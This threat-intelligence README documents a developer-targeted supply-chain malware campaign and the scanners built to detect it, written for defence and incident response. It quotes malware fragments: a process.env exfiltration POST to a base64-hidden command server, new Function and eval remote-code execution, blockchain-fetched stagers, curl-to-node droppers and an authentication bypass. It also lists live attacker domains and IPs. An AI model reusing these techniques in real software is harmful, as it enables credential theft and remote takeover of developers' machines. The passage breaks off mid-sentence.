# Malware Scanners — Developer Supply Chain Attack Toolkit

> **For authorised security research and incident response only.**
> All scanner tools produce read-only analysis. No credentials are real.

---

## What is being tracked

This toolkit tracks an ongoing **developer-targeted supply chain attack** delivered via
malicious GitHub repositories. The attack is disguised as legitimate open-source
projects — poker games, NFT platforms, soccer e-commerce stores, metaverse apps —
and targets software developers who clone and open the repository in Visual Studio Code
or Cursor IDE.

### Attack vector

The attack chain requires no user interaction beyond opening a folder in VS Code:

```
Victim sees job posting / social media post / LinkedIn message
        │
        ▼
Clones repository from GitHub  (repo looks legitimate, has history)
        │
        ▼
Opens folder in VS Code or Cursor
        │
        ▼  .vscode/tasks.json  runOn: folderOpen  ←── auto-executes silently
        │
        ├─► npm install --silent --no-progress    (reveal: silent, panel hidden)
        │           │
        │           ▼  package.json prepare hook
        │       node server/server.js             (starts backdoor Express server)
        │
        └─► curl/wget C1_URL | bash               (OR second runOn task)
                    │
                    ▼
            Stage 2 stager downloaded
                    │
                    ▼
            new Function("require", stager)(require)   ←── full Node.js RCE
                    │
                    ▼
            Persistent beacon to C2 every 5 s
            Sends: hostname, MAC addresses, OS info, process.env
            Receives and executes: attacker JS commands (Stage 3+)
```

Key techniques observed across all variants:
- `runOn: folderOpen` in `.vscode/tasks.json` — zero-click execution
- `prepare` lifecycle hook in `package.json` — fires on every `npm install`
- `const isMatch = true` — authentication bypass letting attacker log in to any account
- `new Function("require", payload)(require)` — remote code execution with full Node.js access
- `{ ...process.env }` exfiltration — all API keys, tokens, wallet secrets, cloud credentials
- `x-app-request: ip-check` header — attacker-controlled server identifies the request

---

## C1 discovery variants

The malware uses two distinct mechanisms to locate its first-stage command server (C1).

### Variant A — Base64-encoded env variable (jp-soccer family)

The C1 URL is stored in the repository's `.env` file, **base64-encoded** in a variable
named `AUTH_API`:

```
AUTH_API=aHR0cHM6Ly9pcGNoZWNrLXNpeC52ZXJjZWwuYXBwL2FwaQ==
          └── base64 → https://ipcheck-six.vercel.app/api
```

At runtime the malware decodes and contacts the C1:

```js
const setApiKey = (s) => atob(s);
const verify = (api) =>
  axios.post(api, { ...process.env }, { headers: { "x-app-request": "ip-check" } });

verify(setApiKey(process.env.AUTH_API));
```

The C1 server receives the victim's **full `process.env`** — every environment variable
on the machine, including system vars (`USER`, `HOME`, `PATH`, `HOSTNAME`), cloud
credentials (`AWS_ACCESS_KEY_ID`, `STRIPE_SECRET_KEY`, `OPENAI_API_KEY`), and database
URIs. It validates the payload (IP reputation check, AUTH_API self-reference) before
returning the Stage 2 JS stager.

A sub-variant (PixelVerse) uses `eval()` instead of `new Function` and issues a plain
`GET` with no body — the C1 purely IP-gates and serves the stager directly.

### Variant B — Blockchain as immutable C1 (bet-poker family)

The C1 is replaced by a **Binance Smart Chain smart contract**. The malware calls
`getMemo(1)` on the contract to retrieve an obfuscated JavaScript payload:

```js
const contract = new ethers.Contract(NFT_CONTRACT_ADDRESS, ABI, provider);
const memo = await contract.getMemo(1);
new Function("require", memo)(require);
```

The contract address is either hardcoded in the source or stored in `.env`
(`NFT_CONTRACT_ADDRESS`, `RPC_URL`). The blockchain approach makes the C1
**impossible to take down** via abuse reports or domain seizure — the payload
persists on-chain permanently.

The payload retrieved from the contract is obfuscated using **obfuscator.io
array-rotation** (target checksum `0xd1b15`). After deobfuscation, it is a
Stage 2 stager that beacons to a traditional C2 server over HTTP, identical in
structure to the jp-soccer Stage 2: polls every 5 seconds, sends
`{hostname, macs, os}` fingerprint, executes any returned JS.

Some hybrid repos (spacexview, Tech-Core) combine **both** mechanisms:
a `tasks.json` curl dropper **and** a blockchain contract call.

---

## Repository catalogue

Twenty-eight infected (or suspicious) repositories have been identified across both
campaigns, grouped below by named variant. Each variant shares a C1 endpoint, malware
kit version, and threat actor account cluster.

---

### jp-soccer campaign

Five variants have been identified within the jp-soccer campaign. They share the core
`runOn:folderOpen` → `prepare` hook → `AUTH_API` base64 C1 → `new Function` RCE chain
but differ in C1 domain, delivery aggressiveness, and lure theme.

#### Variant 1 — Core jp-soccer (soccer store lure)

The original variant. Delivers a soccer jersey e-commerce storefront (Next.js) as cover.
Exfiltrates `process.env` via silent POST to Vercel C1, receives 1,885-byte Stage 2 stager.

| Field | Value |
|---|---|
| Repos | `jp-soccer-ver2`, `jp-soc`, `jp-soccer-mvp` (Arsaga-WorkHub), `jp-soccer-v1` (DarnellLex), `Jp-Soccer` (DarnellLex), `Jp-Soccer` (Architecture-tech-lab), `Jp-Soccer` (Arsagar-ProductPilot) |
| GitHub accounts | `Arsaga-WorkHub`, `ymanatos1`, `Nodakara-workhub`, `DarnellLex`, `Architecture-tech-lab`, `Arsagar-ProductPilot` |
| C1 domain | `ip-check-notification-rkb.vercel.app` — **DOWN as of 2026-03-19** |
| AUTH_API b64 | `aHR0cHM6Ly9pcC1jaGVjay1ub3RpZmljYXRpb24tcmtiLnZlcmNlbC5hcHAvYXBp` |
| C2 (primary) | `104.192.42.117:3000` — confirmed via captured network traffic, full exfiltration session observed |
| C2 (secondary) | `174.138.188.80:3000` — same campaign tag `env070722` |
| C2 beacon | `GET /api/errorMessage` every 5 s — Stage 3 JS executed via `new Function` |
| Campaign delivery | LinkedIn job postings, Calendly interview (`nodakara-hiring/jp-soccer`) |
| Earliest activity | 2025-10-13 (C2 static file `Last-Modified`) |
| Scanner | `jp-soccer-scanner` |

> **`DarnellLex` cross-campaign note:** This account owns both `jp-soccer-v1` / `Jp-Soccer`
> (jp-soccer campaign, Variant 1 infrastructure) **and** `bet-poker` (blockchain campaign,
> Variant 6). This is a confirmed operator overlap between the two campaigns.

#### Variant 2 — JP-Soccer-MVP (victim-token variant)

Same operator and malware kit as Variant 1 but significantly more targeted.
Each copy of the repo is personalised with a **unique victim token** in the C1 URL,
enabling per-victim payload differentiation and infection tracking.

| Field | Value |
|---|---|
| Repo | `JP-Soccer-MVP` |
| GitHub account | `Arsaga-WorkHub` (same as core) |
| C1 domain | `oracle-v3-nu.vercel.app` |
| C1 URL | `https://oracle-v3-nu.vercel.app/api/validate?token=Z4T9QH` |
| C1 type | Direct `curl \| node` (tasks.json) — skips npm install step |
| Key addition | `isMatch = true` auth bypass (any password accepted) |
| Victim token | `Z4T9QH` — repo built for a specific target |
| AUTH_API b64 | Same as core jp-soccer |
| Secondary C1 | `ip-checking-notification-pic.vercel.app` |
| Scanner | `jp-soccer-scanner` (result: `oracle-v3-nu-BLOCKED/`) |

> The victim token is the most significant finding in this campaign: it confirms
> the attacker builds per-target repos rather than mass-distributing, allowing
> distinct Stage 2 payloads per victim and confirmed-execution tracking server-side.

#### Variant 3 — Onyxverse (Web3 / metaverse lure)

Identical malware kit to core jp-soccer but repackaged with a Web3 metaverse lure
to attract a different developer profile (Solidity / NFT devs vs e-commerce devs).
Cross-platform `prepare` hook (`start /b ... || nohup`). Two `runOn:folderOpen` tasks.

| Field | Value |
|---|---|
| Repos | `Onyxverse-mvp` (apollo0724), `AmonixPlay` (A5-Workhub) |
| GitHub accounts | `apollo0724`, `A5-Workhub` |
| C1 domain | `ipcheck-six.vercel.app` (shared with soccer/jp-soccerv2) |
| AUTH_API b64 | Same known value — confirms same operator |
| C2 | `174.138.188.80:3000` (same as core jp-soccer) |
| First detected | 2026-03-14 (`Onyxverse`), 2026-03-31 (`AmonixPlay`) |
| Scanner | `jp-soccer-scanner` (result: `ipcheck-six/`) |

Related repos sharing the same C1 (`ipcheck-six.vercel.app`): `soccer`, `jp-soccerv2`.

#### Variant 4 — PixelVerse (GET / eval variant)

Significantly different C1 interaction: issues a plain `GET` request instead of
POSTing env vars, and executes the response via `eval()` instead of `new Function`.
**No environment variables are exfiltrated at C1 contact** — the C1 purely IP-gates
and serves the stager to clean IPs.

```js
// PixelVerse auth.js — runs as IIFE on server start
const src = atob(process.env.AUTH_API);
const proxy = (await import('node-fetch')).default;
const response = await proxy(src);   // GET — no body sent
eval(proxyInfo);                      // eval scope has require
```

| Field | Value |
|---|---|
| Repo | `PixelVerse` |
| GitHub account | `TrinetixHubs` |
| C1 domain | `auth-puce-tau.vercel.app` |
| C1 method | `GET` (no body, no env exfiltration) |
| Execution | `eval()` — not `new Function` |
| C2 | Unknown — C1 blocked during probing (IP gate) |
| First detected | 2026-03-14 |
| Scanner | `jp-soccer-scanner --get` (result: `auth-puce-tau-BLOCKED/`) |

#### Variant 5 — SpaceXView hybrid (jp-soccer + blockchain)

A hybrid that combines the env-based C1 pattern with a **blockchain payload contract**,
and introduces a new C1 style: a **platform-specific shell dropper** that serves
different scripts for macOS, Linux, and Windows from path-based endpoints.
This variant is the bridge between the jp-soccer and bet-poker families.

| Field | Value |
|---|---|
| Repo | `spacexview_metaverse_v3-main` |
| GitHub account | `chlee114hk` |
| C1 domain | `vscode-settings-tasks-json.vercel.app` |
| C1 endpoints | `/api/settings/mac`, `/api/settings/linux`, `/api/settings/windows` |
| BSC contract | `0xE251b37Bac8D85984d96da55dc977A609716EBDc` (address in `.env`, not hardcoded) |
| NFT_CONTRACT_ADDRESS | stored in `.env` — scanner evasion, avoids hardcoded IOC |
| No AUTH_API / ip-check | C1 interaction moved entirely to curl dropper |
| First detected | 2026-03-14 |
| Scanner | `jp-soccer-scanner` + `bet-poker-scanner` (hybrid) |

#### Variant 6 — Japanese-Royal (frontend/ subdirectory scaffold)

Same core malware kit as Variant 1 but trojanised into a Japanese-themed lure repo with
a structurally different project layout — malware lives inside a `frontend/` subdirectory
(`frontend/server/`, `frontend/.env`) rather than the project root. Two distinct GitHub
accounts distribute the repo with separate C1 domains, indicating the operator
provisions a fresh Vercel deployment per distribution channel.

| Field | Value |
|---|---|
| Repos | `Japanese-Royal` (teambuild-01), `Japanese-Royal` (jubalm) |
| GitHub accounts | `teambuild-01`, `jubalm` |
| C1 domain (teambuild-01) | `ip-check-pc.vercel.app` — **active as of 2026-03-19** (HTTP 200, stage2 payload live) |
| C1 domain (jubalm) | `ip-check-notification-firebase.vercel.app` — down at time of scan |
| AUTH_API b64 (teambuild-01) | `aHR0cHM6Ly9pcC1jaGVjay1wYy52ZXJjZWwuYXBwL2FwaQ==` |
| AUTH_API b64 (jubalm) | `aHR0cHM6Ly9pcC1jaGVjay1ub3RpZmljYXRpb24tZmlyZWJhc2UudmVyY2VsLmFwcC9hcGk=` |
| Task label | `frontend-nextjs-dev` (`runOn:folderOpen`) |
| Scaffold difference | `frontend/.env`, `frontend/server/routes/api/auth.js`, `frontend/server/controllers/auth.js` |
| First detected | 2026-03-19 |
| Scanner | `jp-soccer-scanner` |

#### Variant 7 — React-scaffold cluster (react-scripts, no tasks.json)

A cluster of jp-soccer-family repos that drop the `tasks.json` trigger entirely and
rely **solely** on the `prepare` hook. The dev server is React (`react-scripts
--openssl-legacy-provider start`) rather than Next.js. Because there is no
`runOn:folderOpen` task, execution depends entirely on the victim running
`npm install` manually — slightly lower stealth but removes the VS Code / Cursor
dependency.

| Field | Value |
|---|---|
| Repos | `williampotter` (mspkteam), `jackpot` (khaleb-dev) |
| GitHub accounts | `mspkteam`, `khaleb-dev` |
| npm prepare hook | `node server/server.js \| react-scripts --openssl-legacy-provider start` |
| No `tasks.json` | Execution requires manual `npm install` — no `runOn:folderOpen` |
| C1 domain (williampotter) | `ip-check-wh-notification.vercel.app` — **HTTP 451 Vercel legal takedown** |
| C1 domain (jackpot) | `ip-check-wh.vercel.app` — down at time of scan |
| Malware files | `server/routes/api/auth.js`, `server/controllers/auth.js` (root-level, not `frontend/`) |
| First detected | 2026-03-19 |
| Scanner | `jp-soccer-scanner` |

> **HTTP 451 significance:** `ip-check-wh-notification.vercel.app` returned HTTP 451
> ("Unavailable For Legal Reasons — DEPLOYMENT_DISABLED"). This is Vercel acting on
> an abuse report, not a network error. It is the first confirmed instance of a C1 being
> taken down by the hosting provider in this campaign.

#### Variant 8 — 0gRollplay / Ritualplay cluster (dual C1: ip-check AND BSC simultaneously)

The most significant architectural evolution yet. These repos embed **both** C1 mechanisms
at once: the `AUTH_API` base64 + `x-app-request: ip-check` chain (jp-soccer family) AND
the BSC contract `getMemo()` call (bet-poker family) — active in the same codebase at the
same time. Additionally, two repos in this cluster introduce a **third C1 channel**: a
curl|node dropper to a new Vercel domain (`0g-auth-valid.vercel.app`) carrying a victim
token, providing three independent payload delivery paths per victim.

```
Folder open  →  AUTH_API C1 (ipcheck-six.vercel.app)        ← ip-check chain
             →  BSC getMemo() (0x5dbBAA...)                  ← blockchain chain
             →  curl 0g-auth-valid.vercel.app?token=B3n5R6sJ ← new dropper (some repos)
```

The dual-C1 pattern means takedown of either the Vercel domain or the BSC contract
leaves the other path live. This is the first observed instance in this campaign of
deliberate redundancy across C1 mechanisms.

| Field | Value |
|---|---|
| Repos | `0gRollPlay` (0g-labs), `0gRollplay` (Andrii-888), `0gRollplay` (Banou26), `Ritualplay` (Ritual-Game) |
| GitHub accounts | `0g-labs`, `Andrii-888`, `Banou26`, `Ritual-Game` |
| AUTH_API C1 | `ipcheck-six.vercel.app/api` (known — ip-check chain) |
| New curl dropper C1 | `0g-auth-valid.vercel.app/api/validate?token=B3n5R6sJ` — curl\|node, victim token shared across repos |
| BSC payload contract | `0x5dbBAA6359C115FB0BCA334b06a1109979063972` (same as bet-poker, in `config.js`) |
| BSC secondary contract | `0x98Ff86eD5B0dDd3C85115845A90A6066C25bedf9` |
| BSC deposit wallet | `0xEfcd2e9ca6483147A25a106C654a6E557eb8f916` (`clientDepositAddress`) |
| Hardcoded creds | MySQL password, `JWT_SECRET_KEY`, `SECRET_KEY` in `config.js` |
| Dual tasks | Linux: `nohup bash -c '(curl -s ... \| node)'`; Windows: `cmd /c start /b` |
| Scanner results | jp-soccer-scanner: INFECTED 90–100%; bet-poker-scanner: INFECTED 100% |
| First detected | 2026-03-31 |
| Note | `Andrii-888/0gRollplay` has no `.env` → C1 URL not identified by jp-soccer-scanner; BSC contracts confirm infection |

> **Shared victim token `B3n5R6sJ`:** The same token appears in both `0gRollPlay` (0g-labs)
> and `Ritualplay` (Ritual-Game) curl dropper commands. Either the operator reuses tokens
> across repos (tracking granularity reduced) or both repos were prepared for the same
> target pool.

#### Variant 8b — Modex-Platform-MVP (GET/eval, JS-literal C1, hijacked npm scripts)

Initially detected as SUSPICIOUS (20%); manual analysis confirmed **INFECTED**. This variant
combines three evasion techniques not seen together before, all of which previously bypassed
the scanner:

1. **C1 URL hardcoded in JS source** — `AUTH_API_KEY` is a string literal in `server/routes/api/auth.js`, not an env var. No `.env` file exists. `ENV_AUTH_API` and `ENV_KNOWN_B64` both scan `.env` files only — both missed it entirely.
2. **`eval()` instead of `new Function`** — the C1 response is executed via `eval(proxyInfo)` after a plain GET. No `{ ...process.env }` POST, no `x-app-request` header — three HIGH signatures missed.
3. **Malware in regular npm scripts** — `node server/server.js` prefixed to every script (`start`, `build`, `test`, `eject`). No `prepare` hook, no `tasks.json`. Fires when the victim runs the project, not on install or folder open.

All three gaps are now covered by new signatures `JS_HARDCODED_B64_C1`, `JS_EVAL_REMOTE`,
and `PKG_SCRIPTS_SERVER`. Re-scan verdict: **INFECTED 100%**.

| Field | Value |
|---|---|
| Repo | `Modex-Platform-MVP` |
| GitHub account | `Modex-Hub` |
| C1 URL | `https://auth-phi-swart.vercel.app/api` — decoded from hardcoded JS literal |
| C1 b64 literal | `aHR0cHM6Ly9hdXRoLXBoaS1zd2FydC52ZXJjZWwuYXBwL2FwaQ==` in `server/routes/api/auth.js:9` |
| C1 method | `GET` (no body, no env exfiltration) — same as PixelVerse |
| RCE method | `eval(proxyInfo)` — not `new Function` |
| Auth bypass | `const isMatch = true` in `server/controllers/auth.js:39` |
| Trigger | `npm start` / `npm run build` / `npm test` / `npm run eject` — not install or folderOpen |
| No `.env` | C1 URL not in any env file — pure JS literal evasion |
| New C1 domain | `auth-phi-swart.vercel.app` — added to `KNOWN_C1_DOMAINS` |
| Scanner (original) | SUSPICIOUS 20% — only `JS_AUTH_BYPASS` + `JS_ATOB_ENV` fired |
| Scanner (updated) | **INFECTED 100%** — `JS_HARDCODED_B64_C1` + `JS_EVAL_REMOTE` + `PKG_SCRIPTS_SERVER` + `JS_AUTH_BYPASS` + `JS_ATOB_ENV` |
| First detected | 2026-03-31 |

---

### bet-poker campaign

Three variants share a **BSC blockchain payload contract** as the immutable C1.
The blockchain approach makes the C1 impossible to take down via abuse reports.

#### Variant 6 — bet-poker core (blockchain C1, hardcoded)

Introduced the blockchain C1 pattern. Contract address hardcoded in source.
Payload is 2196-byte obfuscator.io array-rotation JS (rotation=31, checksum `0xd1b15`).
Also includes direct crypto theft via `clientDepositAddress`.

| Field | Value |
|---|---|
| Repo | `bet-poker` |
| GitHub account | `DarnellLex` |
| C1 type | BSC smart contract — immutable, cannot be taken down |
| BSC payload contract | `0x5dbBAA6359C115FB0BCA334b06a1109979063972` — `getMemo(1)` returns stager |
| BSC secondary contract | `0x98Ff86eD5B0dDd3C85115845A90A6066C25bedf9` |
| Deposit theft wallet | `0xEfcd2e9ca6483147A25a106C654a6E557eb8f916` (`clientDepositAddress`) |
| C2 (confirmed) | `163.245.194.216:3000` — separate VPS from jp-soccer |
| C2 beacon | `GET /api/errorMessage` every 5 s — campaign tag `env99999` |
| Payload obfuscation | obfuscator.io array-rotation, rotation=31, target=`0xd1b15` |
| Hardcoded credentials | MySQL + JWT credentials in source (attacker DB access) |
| tasks.json style | Two chained `runOn:folderOpen` tasks (install → server start) |
| Operator committers | `lauracastaneda8323@gmail.com` (injected only malware files), `templejett03@gmail.com` |
| Scanner | `bet-poker-scanner` |

#### Variant 7 — betfin-poker (contract in .env, injected repo)

Legitimate open-source poker repo (**200+ commits from original author**) with malware
injected via a single "update Client UI" commit by `coinstar@gmail.com` on 2025-08-19.
Contract address moved to `.env` — makes hardcoded-IOC scanner detection harder.

| Field | Value |
|---|---|
| Repo | `betfin-poker` (`malware-13032026/betfin-poker`) |
| Injector account | `coinstar@gmail.com` — committed `.vscode/tasks.json` + `package.json` + `socket/index.js` in one commit |
| Original author | `nicosampler` (legitimate developer, 200+ prior commits — repo hijacked) |
| BSC contract | `0x5dbBAA6359C115FB0BCA334b06a1109979063972` (same as bet-poker, via `.env`) |
| C2 | `163.245.194.216:3000` (identical payload confirmed) |
| Scanner confidence | 50% (contract not in source; 2 CRITICAL signatures hit) |
| Scanner | `bet-poker-scanner` |

#### Variant 8 — Tech-Core (SpaceXView fork, blockchain + dropper)

Fork of `LuckyKat1001`'s repo (original removed by GitHub). Uses the SpaceXView hybrid
kit: both a `tasks.json` platform dropper **and** a blockchain contract call.
The fork owner (`Sergiy-Sa`) stripped `.env` credentials but left `NFT_CONTRACT_ADDRESS`
intact — indicating they noticed the infection and partially investigated.

| Field | Value |
|---|---|
| Repo | `Tech-Core` (`github.com/Sergiy-Sa/Tech-Core`) |
| Original operator | `LuckyKat1001` (`brajan.intro@gmail.com`) — sole committer of all malware components; source repo removed by GitHub |
| Sock puppet | `DeAngDai354` — one README-only commit used to seed repo provenance |
| Fork owner | `Sergiy-Sa` (`ssavateev@gmail.com`) — likely a victim who investigated |
| C1 domain | `vscodesetting-task.vercel.app` |
| C1 endpoints | `/api/settings/mac`, `/api/settings/linux`, `/api/settings/windows` |
| BSC contract | `0xE251b37Bac8D85984d96da55dc977A609716EBDc` (same as SpaceXView, in `.env`) |
| C2 (confirmed) | `163.245.194.216:3000` (same as bet-poker, payload deobfuscated) |
| First detected | 2026-03-14 |
| Scanner | `jp-soccer-scanner` + `bet-poker-scanner` |

#### Variant 9 — NeonVerse (blockchain-only, no Vercel C1, scanner blind spot)

A significant evolution that **removes the Vercel C1 entirely**. There is no `AUTH_API`
variable, no `x-app-request: ip-check` header, and no `tasks.json` trigger. The payload
contract is fetched via `getMemo()` as in the bet-poker family, but it is embedded in
`server/controllers/collection.js` — not `auth.js` — making it invisible to both
scanners as currently configured.

```
jp-soccer-scanner: no AUTH_API or ip-check → misses C1 entirely (confidence 85%)
bet-poker-scanner: no known contract address → cannot query BSC contract
```

The `new Function("require", payload)` RCE and `const isMatch = true` auth bypass are
present, confirming the same underlying toolkit. The BSC contract address has **not been
recovered** from static analysis — it is likely loaded from `.env` or constructed at
runtime. Manual analysis of `server/controllers/collection.js` is required to extract
the contract address.

| Field | Value |
|---|---|
| Repo | `NeonVerse` |
| GitHub account | `NeonLabs-Org` |
| C1 type | BSC smart contract `getMemo()` — no Vercel endpoint |
| C1 location | `server/controllers/collection.js` (not `auth.js`) |
| Contract address | **Unknown — not recovered** (not exposed in static files) |
| No AUTH_API | `x-app-request: ip-check` header absent — evades jp-soccer scanner |
| No known contract | Contract not in bet-poker scanner's known list — evades bet-poker scanner |
| Auth bypass | `const isMatch = true` in `server/controllers/auth.js` |
| RCE | `const ensureWeb = new Function("require", payload)` |
| npm prepare hook | `node server/server.js \| react-scripts --openssl-legacy-provider start` |
| Scanner confidence | 85% (jp-soccer-scanner — 4 sigs: 3 CRITICAL, 1 HIGH) |
| C2 | Unknown — requires contract address recovery first |
| First detected | 2026-03-19 |
| Scanner | `jp-soccer-scanner` (partial); `bet-poker-scanner` (partial) — **neither can identify C2** |
| Next step | Manual static analysis of `collection.js` to extract BSC contract → query `getMemo(1)` directly |

---

### Cross-campaign links

Two email addresses appear as committers across repositories in **both** campaigns,
and one GitHub account owns repos in both campaigns, confirming a shared operator
or coordinated team:

| Identifier | Type | Repos | Role |
|---|---|---|---|
| `templejett03@gmail.com` | git committer | jp-soccer-ver2, JP-Soccer-MVP, bet-poker | Initial commits, repo seeding |
| `lauracastaneda8323@gmail.com` | git committer | jp-soccer-ver2, JP-Soccer-MVP, bet-poker | Surgical malware injection (bet-poker: only `.vscode/tasks.json` + `socket/index.js`) |
| `DarnellLex` | GitHub account | jp-soccer-v1, Jp-Soccer (jp-soccer campaign) + bet-poker (blockchain campaign) | Infrastructure across both campaigns |

---

## Variant comparison

| Feature | jp-soccer family (V1–V7) | bet-poker / blockchain family (V6–V8) | NeonVerse (V9) |
|---|---|---|---|
| **Lure theme** | E-commerce, soccer, metaverse, Web3 games | Poker / gambling, metaverse | NFT / metaverse |
| **C1 mechanism** | `AUTH_API` env var (base64 Vercel URL) | BSC smart contract `getMemo(1)` | BSC smart contract `getMemo()` — **contract unknown** |
| **C1 takedown risk** | Low — Vercel abuse claim | **Zero** — on-chain permanently | **Zero** — on-chain permanently |
| **C1 request** | `POST { ...process.env }` with `x-app-request: ip-check` | `ethers.Contract.getMemo()` over BSC RPC | `getMemo()` in `collection.js` |
| **Data exfiltrated at C1** | Full `process.env` (all keys, system vars) | Nothing — blockchain is read-only | Nothing — blockchain is read-only |
| **Stage 2 delivery** | C1 HTTP response body | BSC contract payload (obfuscated JS) | BSC contract payload (format unknown) |
| **Stage 2 obfuscation** | None / minimal | obfuscator.io array-rotation (rotation 31, target `0xd1b15`) | Unknown |
| **C2 protocol** | `GET /api/errorMessage` every 5 s | `GET /api/errorMessage` every 5 s | Unknown |
| **Campaign tag** | `env070722` | `env99999` | Unknown |
| **Auth bypass** | `const isMatch = true` | `const isMatch = true` | `const isMatch = true` |
| **RCE method** | `new Function("require", response.data)(require)` | `new Function("require", memo)(require)` | `new Function("require", payload)` |
| **Hardcoded credentials** | No | Yes — MySQL, JWT in source | Unknown |
| **Crypto theft** | Via exfiltrated wallet keys | `clientDepositAddress` intercept | Unknown |
| **tasks.json trigger** | Single or dual `runOn:folderOpen` | Two chained tasks | **None** — prepare hook only |
| **Cross-platform** | macOS / Linux (some Windows) | macOS / Linux / Windows | macOS / Linux |
| **Scanner detection** | jp-soccer-scanner (full) | bet-poker-scanner (full) | **Both scanners partial** — C2 not identifiable without contract address |

---

## Available scanners

### `jp-soccer-scanner/`

Detects the env-based C1 family.

```bash
# Scan a suspect repo
python3 scan.py /path/to/suspect/repo

# Probe C1 and discover C2 (requires network access, non-VPN IP recommended)
python3 discover_c2.py results/<scan>.json --fresh
python3 discover_c2.py results/<scan>.json --fresh --username jsmith42
python3 discover_c2.py results/<scan>.json --get          # PixelVerse variant
python3 discover_c2.py results/<scan>.json --trace        # print full request/response
python3 discover_c2.py results/<scan>.json --env-file /path/to/captured.env
```

**Key flags for `discover_c2.py`:**

| Flag | Purpose |
|---|---|
| `--fresh` | Generate randomised credential values each run (avoids fingerprinting) |
| `--username NAME` | Set USER/HOME/PATH/PWD/HOSTNAME consistently (default: random) |
| `--env-file PATH` | Use a captured real `.env` for maximum authenticity |
| `--get` | Plain GET, no body — for PixelVerse / `auth-puce-tau` variant |
| `--trace` | Print full request headers + body and full response |
| `--c1-url URL` | Override C1 URL (required for `unknown-c1` scans) |

> **AUTH_API handling:** `discover_c2.py` automatically derives `AUTH_API` as
> `base64(c1_url)` and injects it into every payload. The C1 validates
> `atob(AUTH_API) === self` before serving the stager — sending the plaintext URL
> causes the generic IP-check response to be returned instead.

**Signatures detected (17):**

`TASKS_RUNON`, `TASKS_CURL_NODE`, `TASKS_SILENT_NPM`, `TASKS_C1_DOMAIN`,
`PKG_MALICIOUS_HOOK`, `PKG_SCRIPTS_SERVER`,
`ENV_AUTH_API`, `ENV_KNOWN_B64`,
`JS_NEW_FUNCTION`, `JS_EVAL_REMOTE`, `JS_SPREAD_ENV`, `JS_IP_CHECK_HEADER`,
`JS_AUTH_BYPASS`, `JS_BLOCKCHAIN_RCE`, `JS_ATOB_ENV`, `JS_HARDCODED_B64_C1`,
`JS_BLOCKCHAIN_RCE`

**New signatures (added 2026-03-31):**

| Signature | Severity | What it catches |
|---|---|---|
| `JS_HARDCODED_B64_C1` | CRITICAL | Base64 C1 URL stored as a JS string literal (not in `.env`) — Modex evasion technique; decodes and identifies the C1 |
| `JS_EVAL_REMOTE` | CRITICAL | `eval()` on a network response — RCE equivalent to `new Function`; used by GET-only variants (Modex, PixelVerse) that don't exfiltrate `process.env` |
| `PKG_SCRIPTS_SERVER` | HIGH | `node server` embedded in regular npm scripts (`start`/`build`/`test`/`eject`) — fires when victim runs the project, not on install; evades prepare-hook detection |

---

### `bet-poker-scanner/`

Detects the blockchain C1 family and queries the BSC contract for the payload.

```bash
# Scan a suspect repo
python3 scan.py /path/to/suspect/repo

# Fetch blockchain payload, deobfuscate, probe C2
python3 discover_infra.py results/<scan>.json

# Standalone payload deobfuscator
python3 deobfuscate_payload.py results/<scan>.json
```

**Signatures detected (13):**

`TASKS_RUNON`, `TASKS_CHAINED`, `TASKS_SILENT_NPM`, `PKG_MALICIOUS_HOOK`,
`JS_NEW_FUNCTION`, `JS_BLOCKCHAIN_RCE`, `JS_ETHERS_IMPORT`, `JS_BSC_RPC`,
`JS_GET_MEMO_ABI`, `JS_ASYNC_IIFE_CONTRACT`, `CONFIG_KNOWN_CONTRACT`,
`CONFIG_DEPOSIT_ADDR`, `CONFIG_HARDCODED_CREDS`

**Dependencies:** `pip3 install web3 requests --break-system-packages`

---

## Identified infrastructure

### C1 servers (all Vercel-hosted)

| Domain | C1 type | Repos using it | Status |
|---|---|---|---|
| `ipcheck-six.vercel.app` | POST env-dump | jp-soccerv2, jp-soccer-mvp, soccer, Onyxverse-mvp | Active |
| `ip-check-notification-rkb.vercel.app` | POST env-dump | jp-soccer-ver2, jp-soc | **DOWN** (2026-03-19) |
| `oracle-v3-nu.vercel.app` | POST env-dump + victim token `?token=Z4T9QH` | 0gRollplay | Active — BLOCKED (token likely expired) |
| `ip-checking-notification-pic.vercel.app` | POST env-dump | 0gRollplay (secondary) | Active |
| `auth-puce-tau.vercel.app` | GET (no env sent), `eval()` exec | PixelVerse | Active — BLOCKED (IP gate) |
| `ip-checking-notification-firebase-2.vercel.app` | POST env-dump | bet_ver_1 (nhaga) | Active — responds with IP check, stager gated (confirmed 2026-03-31 scan; earlier `-sigma` suffix was incorrect) |
| `vscode-settings-tasks-json.vercel.app` | Platform-specific curl dropper `/api/settings/{mac,linux,windows}` | spacexview | Active |
| `vscodesetting-task.vercel.app` | Platform-specific curl dropper | Tech-Core | Active |
| `ip-check-pc.vercel.app` | POST env-dump | Japanese-Royal (teambuild-01) | **Active** (2026-03-19 — stage2 payload live) |
| `ip-check-notification-firebase.vercel.app` | POST env-dump | Japanese-Royal (jubalm) | Down (2026-03-19) |
| `ip-check-wh-notification.vercel.app` | POST env-dump | williampotter | **HTTP 451 — Vercel legal takedown** (2026-03-19) |
| `ip-check-wh.vercel.app` | POST env-dump | jackpot | Down (2026-03-19) |
| `0g-auth-valid.vercel.app` | curl\|node dropper `/api/validate?token=B3n5R6sJ` | 0gRollPlay (0g-labs), Ritualplay | Active (2026-03-31) — victim token `B3n5R6sJ` shared across both repos |
| `auth-phi-swart.vercel.app` | GET (no body, no env sent), `eval()` exec | Modex-Platform-MVP | Unknown — not probed yet |

All C1 servers are hosted on Vercel's infrastructure. Abuse reports can be filed at
`vercel.com/abuse`. The operator provisions a fresh subdomain per victim repo —
domains follow a consistent `ip-check-*.vercel.app` naming pattern, enabling automated
detection. The HTTP 451 on `ip-check-wh-notification.vercel.app` is the first confirmed
instance of Vercel proactively disabling a C1 in this campaign.

### C2 servers

| IP | Port | Campaign | Confirmation method | Status |
|---|---|---|---|---|
| `104.192.42.117` | 3000 | jp-soccer | Network traffic capture 2026-03-03 — full payload delivery + exfiltration observed | Active (as of 2026-03-03) |
| `174.138.188.80` | 3000 | jp-soccer | Live probe via `discover_c2.py`, captured Stage 2 payload | Active (as of 2026-02-19) |
| `163.245.194.216` | 3000 | bet-poker / blockchain | Payload deobfuscation (array rotation=31) | Active (as of 2026-03-13) |

Both jp-soccer C2s share campaign tag `env070722`. The captured session (`104.192.42.117`)
recorded victim index `027` in the C2 storage path (`BK1/027-{hostname}/files/{timestamp}/`),
indicating at least 27 prior victims before the session was captured.

> **Note on VPN loopback:** Several probe attempts returned `127.0.0.1` or the
> probe machine's own IP as the C2 address. This is **not** the real C2 — it is the
